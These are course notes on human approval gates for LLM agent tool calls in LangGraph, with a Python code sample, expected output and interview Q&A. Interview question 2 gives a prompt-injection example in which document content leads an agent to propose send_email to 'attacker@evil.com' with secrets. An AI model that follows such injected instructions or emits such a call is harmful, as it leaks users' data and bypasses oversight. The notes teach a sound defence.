# Notes — Tool Approval

> Module: **09 — Human-in-the-Loop** | Subtopic: **04**

---

## 1. Introduction

Tool-calling turns an LLM from a passive chatbot into an actor that mutates real-world systems—issuing refunds, modifying CRM records, sending emails, or executing SQL. Because a single hallucinated parameter (e.g., refunding `$500` instead of `$50`, or emailing the wrong domain) can cause immediate harm, **tool approval** is the most common and highest-leverage Human-in-the-Loop pattern in production agent systems.

## 2. What Is the Concept?

**Tool approval** interposes a deterministic policy gate between an agent proposing a tool call and the runtime invoking that tool. Depending on the tool's risk classification and arguments, the graph either:
- **Auto-executes** safe, read-only tools immediately (e.g., `search_kb`, `get_order_status`).
- **Pauses** via `interrupt()` for high-risk or irreversible tools (e.g., `issue_refund`, `send_email`, `delete_record`), surfacing the exact call name and arguments so a human can:
  1. **Approve:** Execute the tool call verbatim.
  2. **Edit:** Patch the tool arguments (e.g., lower refund amount or rewrite email subject) and execute the updated call.
  3. **Reject:** Skip execution and append a feedback message so the agent knows *why* it was blocked and can respond or re-plan safely.

## 3. Why It Is Important

- **Least-Privilege Execution:** Gives agents broad reasoning power without granting unchecked write permissions.
- **Surgical Human Effort:** Auto-approving read-only tools eliminates alert fatigue so humans only inspect risky actions.
- **Correction Without Restart:** Editing a single wrong argument (e.g., `$200` → `$50`) avoids discarding the agent's entire reasoning trace.
- **Defense Against Prompt Injection:** Even if untrusted input tricks an agent into proposing a malicious tool call, a human approval gate catches the unexpected call and arguments before execution.

## 4. Core Concepts & Terminology

- **Policy Gate / Tool Firewall:** Deterministic logic deciding whether a proposed tool call requires human approval based on tool name, arguments, and user role.
- **Tool Call Spec:** Structured dict containing `id`, `name`, and `args` (mirroring LangChain's `tool_calls` format).
- **Approve / Edit / Reject Contract:**
  - `{"action": "approve", "reviewer": "..."}`
  - `{"action": "edit", "reviewer": "...", "args": {...}}`
  - `{"action": "reject", "reviewer": "...", "feedback": "..."}`
- **Synthetic Rejection Observation:** A tool result message explaining `"Tool call rejected by reviewer: <reason>"` so the agent loop remains valid (every tool call gets a corresponding result).
- **Argument Re-Validation:** Checking edited arguments against schema/business constraints before invoking the tool (never blindly trust edited JSON).

## 5. How It Works Internally

1. A planner node (LLM or deterministic stub) produces a pending `tool_call = {"id": ..., "name": ..., "args": {...}}`.
2. `policy_gate` checks whether `tool_call["name"]` is in `SENSITIVE_TOOLS` (or exceeds dynamic argument thresholds).
   - If safe: sets `approved_tool_call = tool_call` and routes straight to `execute_tool`.
   - If sensitive: routes to `tool_review`.
3. `tool_review` calls `interrupt({"tool_call": ..., "risk_reason": ..., "allowed_actions": ["approve", "edit", "reject"]})`.
4. When resumed with `Command(resume=decision)`:
   - **`approve`:** Forwards original `tool_call` to `execute_tool`.
   - **`edit`:** Merges/replaces `args`, validates schema/bounds, records the diff in `audit_log`, and forwards the edited `tool_call` to `execute_tool`.
   - **`reject`:** Routes to `handle_rejection`, which appends a clear denial result *without* invoking the tool!
5. `execute_tool` runs in a **separate node** after `tool_review` so replaying `tool_review` can never trigger a tool twice.

## 6. Architecture & Execution Flow

```mermaid
flowchart TD
    S([START]) --> P[agent_plan]
    P --> G{policy_gate}
    G -->|safe / read-only| EX[execute_tool]
    G -->|sensitive / mutating| R[tool_review]
    R --> I{"interrupt(tool_call + args)"}
    I -.-> H[Human Reviewer]
    H -.->|"approve / edit / reject"| I
    I -->|approve| EX
    I -->|"edit (validate args)"| EX
    I -->|reject| RJ[handle_rejection]
    EX --> F[finalize_response]
    RJ --> F
    F --> E([END])
```

## 7. Important APIs, Classes, Methods & Parameters

| API / Pattern | Module / Location | Role in Tool Approval |
| :--- | :--- | :--- |
| `interrupt(payload)` | `langgraph.types` | Suspends execution and exposes tool name, args, and allowed actions |
| `Command(resume=...)` | `langgraph.types` | Delivers `approve`, `edit`, or `reject` decision from reviewer |
| `Command(goto=..., update=...)` | `langgraph.types` | Atomically updates `pending_tool_call` / `audit_log` and routes to `execute_tool` or `handle_rejection` |
| `InMemorySaver` | `langgraph.checkpoint.memory` | Persists pending tool call across pause/resume |
| `ToolMessage` (when using LLMs) | `langchain_core.messages` | Pairs rejected/executed results back to `tool_call["id"]` in chat histories |

## 8. Syntax & Code Explanations

```python
def tool_review(state: ToolAgentState) -> Command[Literal["execute_tool", "handle_rejection"]]:
    call = state["pending_tool_call"]
    decision = interrupt({
        "tool_name": call["name"],
        "args": call["args"],
        "risk_reason": f"'{call['name']}' performs an external write operation.",
        "allowed_actions": ["approve", "edit", "reject"],
    })

    action = str(decision.get("action", "")).lower()
    if action == "approve":
        return Command(goto="execute_tool", update={"active_tool_call": call})
    if action == "edit":
        edited_args = decision.get("args")
        if not isinstance(edited_args, dict):
            raise ValueError("Edit action requires an 'args' dict.")
        # Re-validate edited arguments before execution!
        updated_call = {**call, "args": {**call["args"], **edited_args}}
        return Command(goto="execute_tool", update={"active_tool_call": updated_call})
    if action == "reject":
        return Command(
            goto="handle_rejection",
            update={"rejection_reason": str(decision.get("feedback", "Denied by reviewer"))},
        )
    raise ValueError(f"Unknown action: {action!r}")
```

Notice we **never mutate** `state["pending_tool_call"]["args"]` in place! Constructing a new dict `{**call, "args": ...}` preserves the original proposed call in state/checkpoints for clean before-vs-after auditing.

## 9. Step-by-Step Implementation

1. Define a deterministic tool registry (`TOOLS`) mapping tool names to functions and a policy table classifying risk levels.
2. Have the planner node emit a structured `pending_tool_call` dict (`id`, `name`, `args`).
3. Implement `policy_gate` to bypass review for safe read-only calls and route risky calls to `tool_review`.
4. Implement `tool_review` with `interrupt()`, strict action validation, non-mutating arg patching, and argument validation.
5. Execute tools **exclusively** inside `execute_tool` (never inside `tool_review`).
6. Provide `handle_rejection` to emit a clear feedback result and avoid dangling tool-call IDs in LLM message histories.

## 10. Practical Example

See [code/01_tool_approval.py](./code/01_tool_approval.py). It uses a **zero-API-key deterministic planner** proposing three scenarios:
1. `search_kb` (safe/read-only) → auto-executes with zero interrupts.
2. `issue_refund` (sensitive) → pauses, reviewer **edits** `amount` from `180.0` down to `50.0`, validates and executes the edited refund.
3. `send_email` (sensitive) → pauses, reviewer **rejects** with feedback, skips email dispatch, and records the synthetic denial output.

## 11. Expected Output

> **Note:** Output below is *illustrative* (`langgraph` is not preinstalled in the audit environment).

```text
=== Case 1: Safe read-only tool (auto-approved) ===
Tool: search_kb | Executed: True | Result: Found 2 KB articles for 'return policy'

=== Case 2: Sensitive refund tool (paused -> edited -> executed) ===
Pending review: issue_refund | args={'order_id': 'ORD-44', 'amount': 180.0}
Executed: True | Result: Refunded $50.00 for ORD-44 (idempotency=refund:call-2)

=== Case 3: Sensitive email tool (paused -> rejected) ===
Pending review: send_email | args={'to': 'all@example.com', 'subject': 'Promo'}
Executed: False | Result: Tool 'send_email' rejected by ops-lead: Too broad recipient list

All tool approval assertions passed.
```

## 12. Real-World Applications

- **Customer Support Agents:** Auto-lookup order status; pause before issuing refunds, credits, or account bans.
- **DevOps / Cloud Copilots:** Auto-run `kubectl get` / log reads; pause before `terraform apply`, restarts, or rollbacks.
- **Sales / Email Assistants:** Draft personalized outreach; require review of recipients, subject, and body before SMTP send.
- **Data / BI Agents:** Run read-only `SELECT` views; gate any `UPDATE`/`DELETE` or schema migration.

## 13. Advantages & Limitations

### Advantages
- Prevents catastrophic or prompt-injected tool calls from hitting production APIs.
- Argument editing turns near-misses into one-step fixes.
- Clean audit record comparing original proposed args vs human-edited args.

### Limitations
- Human-in-the-loop latency slows down multi-tool loops if too many tools are flagged sensitive.
- Reviewers can rubber-stamp ("approval fatigue") if interrupt payloads lack clear risk explanations or diffs.
- Even approved tool calls should still use backend RBAC, rate limits, and idempotency keys (defense in depth).

## 14. Common Mistakes & Troubleshooting

1. **Mutating `args` in place:** Overwrites the original proposal, destroying auditability of what the agent originally asked for.
2. **Skipping validation on edited args:** Trusting human-supplied JSON without checking types/bounds (e.g., negative refund or unknown tool name) introduces bugs.
3. **Executing the tool inside `tool_review` before `interrupt()`:** Obviously catastrophic—and even after `interrupt()`, coupling execution with review makes replay hazards easier to introduce.
4. **Dangling `tool_call_id` with LLMs:** When rejecting an LLM-generated tool call, failing to append a matching `ToolMessage(tool_call_id=..., content="Rejected: ...")` causes OpenAI/Anthropic APIs to reject the next turn!
5. **Flagging *every* tool as sensitive:** Creates approval fatigue; auto-approve truly read-only, non-sensitive lookups.

## 15. Best Practices

- Maintain an explicit **allow-list** of safe read-only tools—default unknown tools to **require approval** (fail closed!).
- Show **risk reason** and **impact summary** (e.g., `"Will charge/credit $180.00 to customer card"`) inside the `interrupt()` payload.
- Preserve both `proposed_tool_call` and `active_tool_call` for compliance audits.
- Pass an idempotency key derived from `tool_call["id"]` into external mutating APIs.

## 16. Comparison with Related Concepts

| Approach | Scope | Allows Arg Editing? | Defense vs Bad Params? |
| :--- | :--- | :--- | :--- |
| **Static `interrupt_before=["tools"]`** | All tool calls indiscriminately | Only via manual `update_state()` | Yes, but noisy |
| **Dynamic `interrupt()` tool gate** | Policy-driven per tool & arg values | Yes, cleanly via `Command(resume=...)` | Yes, low noise |
| **Guardrail / Regex Validator** | Automated deterministic rules | No (blocks or retries) | Partial (cannot judge business intent) |

## 17. Key Takeaways

- Default to **fail closed**: only explicitly safe read-only tools bypass human review.
- Support `approve`, `edit`, and `reject` so humans can steer agents efficiently without full restarts.
- Always **re-validate** edited arguments and keep tool execution in its own downstream node.
- Preserve both original and edited tool-call specs for clean auditing.

## 18. Interview Questions & Answers

1. **Q: Why should unknown tools default to requiring approval rather than auto-executing?**
   **A:** Fail-closed policy prevents newly added or misconfigured write tools from bypassing oversight silently. Only explicitly audited, side-effect-free read tools belong on the auto-approve allow-list.

2. **Q: How does tool approval mitigate prompt injection attacks?**
   **A:** Even if malicious content inside a document tricks an LLM into proposing `send_email(to="attacker@evil.com", body=secrets)`, the deterministic policy gate pauses before execution and exposes the exact tool name and arguments to a human reviewer, who sees the anomaly and rejects it.

3. **Q: When an LLM proposes a tool call and the human rejects it, what must you feed back into the message state?**
   **A:** A synthetic `ToolMessage` referencing the exact `tool_call_id` stating that the reviewer rejected the call and why. Otherwise, LLM providers reject subsequent turns due to an unmatched tool call, and the model wouldn't know it should refrain from retrying blindly.

4. **Q: Why validate human-edited tool arguments before executing the tool?**
   **A:** UI bugs, typos, or malicious callers could supply invalid types, negative amounts, or out-of-policy values (e.g., refunding more than the order total). Server-side validation enforces invariants regardless of whether input came from an LLM or a human.

5. **Q: How do you reduce reviewer approval fatigue in tool-heavy agents?**
   **A:** Use risk-tiered policies (auto-approve read-only tools and low-value actions under clear thresholds), highlight *why* a call paused, and surface concise diffs/impact summaries instead of raw nested JSON blobs.

## 19. Official Documentation & References

- [Interrupts Guide](https://docs.langchain.com/oss/python/langgraph/interrupts)
- [Durable Execution](https://docs.langchain.com/oss/python/langgraph/durable-execution)
- [Persistence Guide](https://docs.langchain.com/oss/python/langgraph/persistence)
- [LangGraph Python API Reference](https://reference.langchain.com/python/langgraph/)
- [LangChain Academy](https://academy.langchain.com/)
